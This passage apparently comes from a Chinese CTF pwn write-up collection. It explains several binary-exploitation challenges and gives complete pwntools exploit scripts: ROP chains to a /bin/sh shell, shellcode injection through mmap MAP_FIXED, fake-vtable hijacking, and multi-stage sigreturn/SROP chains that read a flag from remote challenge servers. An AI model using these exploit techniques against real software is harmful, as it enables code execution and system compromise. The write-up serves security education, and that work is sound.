    pop_rdi = rop.find_gadget(["pop rdi", "ret"]).address
    ret = rop.find_gadget(["ret"]).address
    binsh = next(libc.search(b"/bin/sh"))
    system = libc.sym["system"]

    *# main returns with rsp == saved_rip+8.  The extra ret keeps the stack*
    *# 16-byte aligned on entry to system().*
    chain = [pop_rdi, binsh, ret, system]
    for i, qword in enumerate(chain):
        view_write(view, p64(qword))
        if i != len(chain) - 1:
            view_seek(view, 8)

    log.success("ROP chain written")
    io.sendlineafter(b"> ", b"0")

    if "--check" in sys.argv:
        io.sendline(b"echo PWNED; id; cat /flag")
        print(io.recvrepeat(1).decode(errors="replace"))
    else:
        io.interactive()

if __name__ == "__main__":
    main()

```



<a id="challenge-101"></a>

### Mission Legend

本题考查真实信号帧的落栈与复用；在有限修正下借用内核已填好的上下文完成多阶段 sigreturn；信号掩码驱动的恢复条件。

epoch 1: 修正 uc\_sigmask \-\> openat\(AT\_FDCWD, g\_echo, O\_RDONLY\)

epoch 2: read\(3, g\_echo, 0x80\)

epoch 3: write\(1, g\_echo, 0x80\)

```Python
from pwn import *
import os
import re
import sys

context(os="linux", arch="amd64", log_level="info")

HERE = os.path.dirname(os.path.abspath(__file__))
BIN = os.path.join(HERE, "pwn")
LIBC = os.path.join(HERE, "libc.so.6")
LD = os.path.join(HERE, "ld-linux-x86-64.so.2")

MODE = os.environ.get("MODE", "local")     *# local / remote*
TARGET = os.environ.get("TARGET", "/flag")
HOST = 'nc1.ctfplus.cn'
PORT = 47518

*# --- binary layout (nm -n pwn) ---*
MARK_RET = 0x19E4          *# legend_mark: ud2 at 0x19e2, ret at 0x19e4*
ECHO_SYSCALL = 0x1A01      *# legend_echo: syscall at 0x1a01; ret at 0x1a03*
ECHO_BUF = 0x5060          *# g_echo*
UC_MASK = 0x128            *# ucontext uc_sigmask*
UC_RIP = 0xA8
UC_RSP = 0xA0
UC_RAX = 0x90
UC_RDI = 0x68
UC_RSI = 0x70
UC_RDX = 0x88

def start():
    return remote(HOST, PORT)

io = start()

def amend(off, val):
    return p32(off) + p32(0) + p64(val & 0xFFFFFFFFFFFFFFFF)

def inspect():
    io.sendline(b"2")
    out = io.recvuntil(b"legend> ")
    m = re.search(rb"record ([0-9a-f]{12,16})", out)
    if not m:
        log.failure("record dump not found")
        sys.exit(1)
    uctx = int(m.group(1), 16)
    mem = {}
    for line in out.decode("latin1").splitlines():
        if re.match(r"^[0-9a-f]{4}:", line):
            off = int(line.split(":")[0], 16)
            for i, b in enumerate(line.split(":")[1].split()):
                mem[off + i] = int(b, 16)
    def q(off):
        return int.from_bytes(bytes(mem[off + i] for i in range(8)), "little")
    return uctx, q

def inscribe(data):
    assert 0 < len(data) <= 0x80
    io.sendline(b"3")
    io.recvuntil(b"hex> ")
    io.sendline(data.hex().encode())
    io.recvuntil(b"legend> ")

def epoch(record_patch, echo_patches):
    assert len(echo_patches) == 4
    io.sendline(b"1")
    io.recvuntil(b"[record] correction> ")
    io.send(record_patch)
    io.recvuntil(b"[echo] amendments> ")
    io.send(b"".join(echo_patches))
    out = io.recvuntil(b"legend> ", timeout=5)
    m = re.search(rb"\[epoch\][^\n]*", out)
    if m:
        log.info(m.group(0).decode("latin1", "replace"))
    return out

def main():
    io.recvuntil(b"legend> ")
    uctx, q = inspect()
    pie = q(UC_RIP) - MARK_RET
    buf = pie + ECHO_BUF
    syscall = pie + ECHO_SYSCALL
    log.success(f"record @ {uctx:#x}  pie @ {pie:#x}")
    log.info(f"echo buffer @ {buf:#x}  syscall @ {syscall:#x}")
    log.info(f"record mask = {q(UC_MASK):#x}")

    *# The inscription is also the path openat() will read.*
    p = TARGET.encode() + b"\x00"
    inscribe(p + b"L" * (0x80 - len(p)))

    *# Epoch 1: clear SIGPIPE in the restored mask, then openat.*
    out = epoch(amend(UC_MASK, 0), [
        amend(UC_RAX, 257),                          *# __NR_openat*
        amend(UC_RDI, (-100) & 0xFFFFFFFFFFFFFFFF),  *# AT_FDCWD*
        amend(UC_RDX, 0),                            *# O_RDONLY*
        amend(UC_RIP, syscall),
    ])

    *# Epoch 2: read(3, g_echo, 0x80)*
    out = epoch(amend(0x30, 0), [
        amend(UC_RAX, 0),
        amend(UC_RDI, 3),
        amend(UC_RDX, 0x80),
        amend(UC_RIP, syscall),
    ])

    *# Epoch 3: write(1, g_echo, 0x80)*
    out = epoch(amend(0x30, 0), [
        amend(UC_RAX, 1),
        amend(UC_RDI, 1),
        amend(UC_RDX, 0x80),
        amend(UC_RIP, syscall),
    ])
    m = re.search(rb"flag\{[^}\r\n]*\}", out)
    if m is None:
        rest = io.recvrepeat(0.5)
        m = re.search(rb"flag\{[^}\r\n]*\}", rest)
        out += rest
    if m:
        log.success("flag: %s" % m.group(0).decode())
        print(m.group(0).decode())
    else:
        log.warning("flag pattern not found; first 0x80 bytes of the last chunk:")
        print(out[:0x80])

if __name__ == "__main__":
    main()

```



<a id="challenge-104"></a>

### 都是月亮的错，都是樱花惹的祸

程序只泄漏 `mmap` 地址，再输入 `mmap` 的六个参数，然后退出。

`MAP_FIXED` 只覆盖 mmap 自己那一页 `libc+0x125000`，长度 `0x1000`，页内容全 0。`00 00` 在 `rax` 可写时可以充当 nop slide。那么就让程序nop到 `0x126000`，这里有`add rsp, 0x38` 这个gadget，跳过保存的 rbx/r12/rbp 和回 main 的地址，然后可以接三次 ret：

1. `flags = libc+0x36a72`：合法 mmap flags，又是 `ret`（低位要带 `0x32`、不能带 `0x4000d`\)

2. `fd = gets`

3. `offset = libc+0x125000`：shellcode 落点

`rdi` 此时是映射地址，`gets` 把 `shellcraft.sh()` 写进指定内存再jmp过去

```Python
#!/usr/bin/env python3
from pwn import *
import sys

context.arch = "amd64"
context.log_level = "info"
libc = ELF("./libc.so.6", checksec=False)

MMAP = 0x1255C0
PAGE = 0x125000
RETG = 0x36A72
LENGTH = 0x1000

if args.REMOTE:
    host, port = sys.argv[1], int(sys.argv[2])
else:
    host, port = None, None

def conn():
    if args.REMOTE:
        return remote(host, port, timeout=8)
    return process("./mmapro")

for i in range(16):
    r = conn()
    leak = u64(r.recvn(8, timeout=5))
    libc.address = leak - MMAP
    flags = libc.address + RETG
    log.info(f"try {i} libc={hex(libc.address)}")
    if (flags & 0x32) != 0x32 or (flags & 0x4000D) != 0:
        log.warning("unlucky flags")
        r.close()
        continue
    r.send(
        p64(libc.address + PAGE)
        + p64(LENGTH)
        + p64(7)
        + p64(flags)
        + p64(libc.sym.gets)
        + p64(libc.address + PAGE)
    )
    sleep(0.2)
    r.sendline(asm(shellcraft.sh()))
    sleep(0.2)
    r.sendline(b"cat flag; cat flag.txt; id")
    out = r.recvrepeat(timeout=4)
    r.close()
    print(out[:400])
    if b"SYC{" in out or b"uid=" in out:
        break
else:
    raise SystemExit("fail")

```

<a id="challenge-102"></a>

### 是好模型吗

`spawn_model` 把名字读进全局 `name_buf[128]`。`print_info` 对 `models[i]` 虚调用 `info()`。`bug()` 可以把 `models[0]` 改成任意指针，只能改一次。

无 PIE，把指针改到 `name_buf+16`，下次 `Name >` 就是伪造的 `Model`。虚调用时 `RAX`/`RDI` 都指向这个对象。

内存布局

struct Model \{
     void \(\*\*vtable\)\(\);   // 对象里是 vtable\+0x10
     int64\_t tokens;
     struct \{ char \*base; size\_t length; size\_t cap; \} handle;
 \};

`info()` 打印 `I am ` \+ `handle`。`handle.base` 指向 GOT 就泄 8 字节。

Coude vptr `0x408C98`，`cout` `0x409080`，`name_buf` `0x4092e0`。`cin >>` 遇空白截断，ROP 地址不能带 `\t\n\r\x0b\x0c`。

后门只改一次。之后每次 spawn 覆盖 `name_buf`。

1. `handle.base = GOT(__libc_start_main)`，libc `-= 0x29dc0`

2. `handle.base = &cout`，泄的是 ostream vptr，`libstdc++ -= 0x223370`

COP（libstdc\+\+ `+0x113764`）\+ `leave; ret`（`0x402a63`）：

\+0x00 cyclic\(16\)
 \+0x10 vptr = name\_buf\+0x18
 \+0x18 COP
 \+0x20 pop rax
 \+0x28 /bin/sh
 \+0x30 pop rbp
 \+0x38 0x4093a0
 \+0x40 one\_gadget 0xebd03
 \+0x48 leave; ret

`leave` 必须在 `+0x48`。不要用 `system()`：它 `sub rsp, 0x388` 会从 `name_buf` 打进 GOT。

`rax` 填 `/bin/sh`

```Python
#!/usr/bin/env python3
from pwn import *
import sys

context.os = "linux"
context.arch = "amd64"
context.log_level = "info"
e = ELF("./ctfers", checksec=False)
BAD = set(b" \t\n\r\x0b\x0c")

def has_bad(addr):
    return any(b in BAD for b in p64(addr))

def conn():
    if args.REMOTE:
        return remote(sys.argv[1], int(sys.argv[2]), timeout=8)
    return process("./ctfers")

def add(io, fake):
    io.sendlineafter(b"Choice > ", b"0")
    io.sendlineafter(b"Name > ", fake)
    io.sendlineafter(b"Tokens > ", b"0")
    io.sendlineafter(b"- 1 > ", b"0")

def show(io):
    io.sendlineafter(b"Choice > ", b"2")

vtable, cout, leave = 0x408C98, 0x409080, 0x402A63
got = e.got["__libc_start_main"]
buf = e.sym["name_buf"]

for i in range(16):
    io = conn()
    try:
        add(io, cyclic(16) + p64(vtable) + p64(0) + p64(got) + p64(8) + p64(8))
        io.sendlineafter(b"Choice > ", str(0xDEADBEEF).encode())
        io.sendline(str(buf + 16).encode())
        show(io)
        io.recvuntil(b"I am ")
        libc = u64(io.recv(8)) - 0x29DC0
        add(io, cyclic(16) + p64(vtable) + p64(0) + p64(cout) + p64(8) + p64(8))
        show(io)
        io.recvuntil(b"I am ")
        libstd = u64(io.recv(8)) - 0x223370
        magic = libstd + 0x113764
        pop_rax = libstd + 0xDA536
        pop_rbp = libstd + 0xAAFB3
        one = libc + 0xEBD03
        binsh = libc + 0x1D8678
        if any(has_bad(a) for a in (magic, pop_rax, pop_rbp, one, binsh)):
            io.close()
            continue
        add(
            io,
            cyclic(16)
            + p64(buf + 24)
            + p64(magic)
            + p64(pop_rax)
            + p64(binsh)
            + p64(pop_rbp)
            + p64(0x4093A0)
            + p64(one)
            + p64(leave),
        )
        show(io)
        io.sendline(b"cat flag")
        out = io.recvrepeat(timeout=4)
        io.close()
        print(out[:500])
        if b"SYC{" in out or b"uid=" in out:
            break
    except Exception as ex:
        log.failure(f"try {i} {type(ex).__name__}: {ex}")
        try:
            io.close()
        except Exception:
            pass
else:
    raise SystemExit("fail")

```



<a id="challenge-89"></a>

### Abraxasig

检查保护

```YAML
Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
```

这个题目有很多额外的检查，根本目的是不让你可以修改 saved rbp和返回地址，只给一个fp指针调用，多余的检查和保护不多赘述

题目给了stage1\~3，完成即可orw拿flag，给了栈地址和libc基址，这里的预期解是SFOP\(段错误导向编程\)，具体算是fSFOP\_ek，算是比较新的手法，虽然实际检查wp时基本全是非预期，但这里只讲预期解



首先fp调用从libc上的 svcudp\_reply 开始

第一个参数是 g\_boot，它的函数序言先建立自己的 rbp；随后从 \[rdi\+0x48\] 取出 vuln\_buf，保存为内部对象指针。其关键数据流可简化为：

1. r12 = \[g\_boot\+0x48\] = vuln\_buf。

2. rax = \[r12\+0x18\]。payload 在 vuln\_buf\+0x18 放置 vuln\_buf\+0x20，所以 rax = vuln\_buf\+0x20。

3. rdi = r12\+0x10 = vuln\_buf\+0x10，作为后续 XDR 对象参数。

4. 间接调用 \*\[rax\+0x28\]。该地址等于 vuln\_buf\+0x48，payload 在这里放置 xdrrec\_eof 的运行时地址。

也就是说，输入中的 fake object 让 svcudp\_reply 从 g\_boot 找到输入缓冲区，再借助缓冲区内的伪造指针把执行流转给 xdrrec\_eof，svcudp\_reply 在调用前还会把 \[vuln\_buf\+0x10\] 清零；这正是传给 xdrrec\_eof 的对象起点

xdrrec\_eof 收到 rdi=vuln\_buf\+0x10 后，从 \[rdi\+0x18\] 取出内部流对象，因此 X2=vuln\_buf\+0x100 由 payload 的 \[vuln\_buf\+0x28\] 指向。它根据 X2 中的游标和长度字段走到读回调调用点

需要如下构造

|X2 相对偏移|payload 值|作用|
|---|---|---|
|`+0x00`|`11`|作为 `sigaction` 的第一个参数，即信号编号 SIGSEGV|
|`+0x40`|`__libc_sigaction` 地址|XDR 读回调的间接调用目标|
|`+0x48`|`0x666`|作为 `sigaction` 第三个参数 `oldact`，用于触发第一次故障|
|`+0x50`|`ACT1` 地址|作为 `sigaction` 第二个参数 `act`|
|`+0x58`|`8`|当前读游标|
|`+0x60`|`8`|结束游标；令二者相等以进入回调准备分支|
|`+0x68`|`1`|剩余长度；令其大于零以进入循环|

当游标相等时，函数从 X2\+0x50 取出 ACT1，从 X2\+0x48 取出 0x666，从 X2 取出信号编号 11，然后执行 call \*\[X2\+0x40\]。最终调用约定为：

- rdi = 11

- rsi = ACT1

- rdx = 0x666

ACT1 的第一个 qword 是 \_\_libc\_sigaction，其余字段清零。因此这一步相当于调用 sigaction\(SIGSEGV, \{sa\_handler=\_\_libc\_sigaction\}, \(void \*\)0x666\)



glibc 2\.39 的 \_\_libc\_sigaction 入口会把第三个参数 rdx 保存到 r8，并把用户传入的 ACT1 转成内核需要的结构后执行 rt\_sigaction 系统调用。内核成功安装 SIGSEGV 的处理函数 \_\_libc\_sigaction 后，glibc 才尝试把旧处理动作写回 oldact 指针。此时 r8=0x666，因此在 \*\(uint64\_t \*\)r8=old\_action 处发生 SIGSEGV

Early Kill\(ek\)发生在 sigaction 的旧动作回写阶段，但新的 SIGSEGV 处理函数已经安装成功。内核随后把 SIGSEGV 递交给刚安装的处理函数，也就是再次进入 \_\_libc\_sigaction

信号处理函数按 amd64 Linux ABI 收到 rdi=signum、rsi=siginfo、rdx=ucontext。由于 glibc 的 \_\_libc\_sigaction 会把第三个参数保存到 r8，这次调用的 r8 指向当前被中断上下文

脚本在候选 ucontext 所在区域之前布局输入：

- ucontext\+0x130 处的 qword 同时是 siginfo 结构开头。把 leave; ret 放在这里后，处理函数将 rsi 指向的 siginfo 当作 act，于是把 leave; ret 注册为下一次 SIGSEGV 的处理函数。

- 处理函数把 ucontext 作为 oldact 输出地址。内核只写入旧动作结构的有效字段；glibc 随后会从自身栈上的旧动作临时区复制约 0x98 字节到 ucontext。这个临时区与输入栈重叠，因此可预置复制尾部。

- 临时区偏移 \+0x38 的 qword 会被复制到 ucontext\+0x28，对应恢复寄存器 r8；临时区偏移 \+0x88 的 qword会被复制到 ucontext\+0x78，对应 rbp。脚本分别写入 0x666 和 PIVOT。

glibc 2\.39 的临时旧动作区相对候选 ucontext 的基址为 ucontext\-0xb0。因此脚本写入地址是 ucontext\-0xb0\+0x38 和 ucontext\-0xb0\+0x88。前 0x20 字节会被内核返回的旧动作字段覆盖，利用只依赖内核不覆盖的尾部数据

第一次信号处理函数返回后，内核执行信号恢复。被中断的 \_\_libc\_sigaction 从旧动作回写位置继续运行，恢复出的 r8=0x666 再次导致写故障。此时第二个 SIGSEGV 处理函数已是 leave; ret。第一次上下文覆盖留下的 rbp=PIVOT，因此处理函数执行 leave; ret 后：

1. leave 将 rsp 设为 PIVOT，并从 \[PIVOT\] 恢复 rbp=PIVOT\+0x700。

2. ret 从 \[PIVOT\+8\] 跳到 \_\_restore\_rt。

3. \_\_restore\_rt 执行 rt\_sigreturn，此时 rsp=PIVOT\+0x10，内核从该处恢复第一个伪造 SROP frame。

用泄漏的 stack 地址计算 64 字节对齐相位，并在从 stack\-0x1600 到 stack\-0x200 的候选范围内喷洒三个关键 qword：第二处理函数地址、旧动作临时区中的 r8 值和 rbp pivot。后续再写完整结构，避免相邻喷洒槽覆盖结构头部

接下来就是SROP 阶段调用

1. 第一个 \_\_restore\_rt 在 rsp=PIVOT\+0x10 处执行 rt\_sigreturn，读取 f1。f1\.rip=stage1，参数寄存器分别为 rdi=0xdeadbeef、rsi=0xcafebabe、rdx=0x1337c0de；f1\.rsp=PIVOT\+0x110

2. PIVOT\+0x110 放置 \_\_restore\_rt，f2 从 PIVOT\+0x118 开始。stage1 返回后再次执行 rt\_sigreturn，恢复 f2 并调用 stage2\(0x42424242\)；f2\.rsp=PIVOT\+0x218

3. PIVOT\+0x218 放置第三个 \_\_restore\_rt，f3 从 PIVOT\+0x220 开始。它恢复后调用无参数的 stage3\(\)，并将 rsp 设为 PIVOT\+0x500

4. stage3 逐字节把编译时 FLAG\_PATH 复制到静态 \.bss 缓冲区 g\_path，只在每轮检查到 g\_stage==2 时写入路径；随后打开 flag、读取并写到 fd 1，这里的flag路径是 /home/ctf/flag，额外的 f4 放在 PIVOT\+0x320，其前置 \_\_restore\_rt 位于 PIVOT\+0x318，作为不同远端信号帧距离下的回退填充，常规路径不需要执行到 f4



#### Exp

```Python
#!/usr/bin/python3
from pwn import *
import os

context(arch='amd64', os='linux', log_level='debug')

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
ATTACH_DIR = os.path.abspath(os.path.join(BASE_DIR, '..', 'Attachments'))
ELF_PATH = os.path.join(ATTACH_DIR, 'chall')
LIBC_PATH = os.path.join(ATTACH_DIR, 'libc.so.6')
LOADER_PATH = os.path.join(ATTACH_DIR, 'ld-linux-x86-64.so.2')

HOST =  'nc1.ctfplus.cn'
PORT = 19692

PUTS_OFF = 0x87be0
SIGACTION_OFF = 0x45340
SVCUDP_OFF = 0x179280
XDRREC_OFF = 0x16f340
RESTORE_OFF = 0x45330
LEAVE_RET_OFF = 0x299d2

VULN_CONT = 0x401948
GUARD3 = 0xDEAD00000000BEEF

elf = ELF(ELF_PATH)
libc = ELF(LIBC_PATH)
# io = process('./chall')
io = remote(HOST, PORT)

def leak(tag):
    io.recvuntil(tag + b': ')
    return int(io.recvline().strip(), 16)

puts_leak = leak(b'puts')
stack = leak(b'stack')
libc_base = puts_leak - PUTS_OFF
log.success('libc base: %#x', libc_base)
log.info('stack (&fp): %#x', stack)

sigaction = libc_base + SIGACTION_OFF
svcudp = libc_base + SVCUDP_OFF
xdrrec = libc_base + XDRREC_OFF
restore = libc_base + RESTORE_OFF
leave_ret = libc_base + LEAVE_RET_OFF

stage1 = elf.symbols['stage1']
stage2 = elf.symbols['stage2']
stage3 = elf.symbols['stage3']
g_path = elf.symbols['g_path']

main_rbp = stack + 8
buf = stack - 0x1fa8
pivot = buf + 0x600
x2 = buf + 0x100
act1 = buf + 0x1b00
phase = stack & 0x3f

log.info('buffer: %#x, pivot: %#x, stack phase: %#x', buf, pivot, phase)

def make_frame(rip, rdi=0, rsi=0, rdx=0, rsp=0, rbp=0):
    frame = SigreturnFrame()
    frame.rdi, frame.rsi, frame.rdx = rdi, rsi, rdx
    frame.rsp, frame.rbp = rsp, rbp
    frame.rip = rip
    frame.eflags = 0x202
    frame.csgsfs = 0x33
    frame['&fpstate'] = 0
    return bytes(frame)

f1 = make_frame(stage1, 0xdeadbeef, 0xcafebabe, 0x1337c0de,
                pivot + 0x110, pivot + 0x700)
f2 = make_frame(stage2, 0x42424242,
                rsp=pivot + 0x218, rbp=pivot + 0x700)
f3 = make_frame(stage3, rsp=pivot + 0x500, rbp=pivot + 0x700)
f4 = make_frame(libc_base + PUTS_OFF, rdi=g_path,
                rsp=pivot + 0x700, rbp=pivot + 0x700)

payload = bytearray(8192)

def put(offset, data):
    payload[offset:offset + len(data)] = data

def put_stack(address, data):
    put(address - buf, data)

# Sprinkle the second signal handler and the two ucontext overwrite values.
for k in range(0x200 + phase, 0x1600, 0x40):
    uctx = stack - k
    put_stack(uctx + 0x130, p64(leave_ret))
    put_stack(uctx - 0xb0 + 0x38, p64(0x666))
    put_stack(uctx - 0xb0 + 0x88, p64(pivot))

# Pivot stack and three SROP frames.
put_stack(pivot, p64(pivot + 0x700))
put_stack(pivot + 0x08, p64(restore))
put_stack(pivot + 0x10, f1)
put_stack(pivot + 0x110, p64(restore))
put_stack(pivot + 0x118, f2)
put_stack(pivot + 0x218, p64(restore))
put_stack(pivot + 0x220, f3)
put_stack(pivot + 0x318, p64(restore))
put_stack(pivot + 0x320, f4)

# act1: handler for the first SIGSEGV is __libc_sigaction itself.
put_stack(act1, p64(sigaction) + p64(0) * 18)

# svcudp_reply -> xdrrec_eof -> sigaction(11, act1, 0x666).
put(0x18, p64(buf + 0x20))
put(0x28, p64(x2))
put(0x48, p64(xdrrec))
put_stack(x2 + 0x00, p64(11))
put_stack(x2 + 0x40, p64(sigaction))
put_stack(x2 + 0x48, p64(0x666))
put_stack(x2 + 0x50, p64(act1))
put_stack(x2 + 0x58, p64(8))
put_stack(x2 + 0x60, p64(8))
put_stack(x2 + 0x68, p64(1))

# Keep the three guarded frame words intact and overwrite only fp.
put(0x1f90, p64(main_rbp))
put(0x1f98, p64(VULN_CONT))
put(0x1fa0, p64(GUARD3))
put(0x1fa8, p64(svcudp))

io.send(bytes(payload))
result = io.recvall(timeout=10)
log.info(result)

```



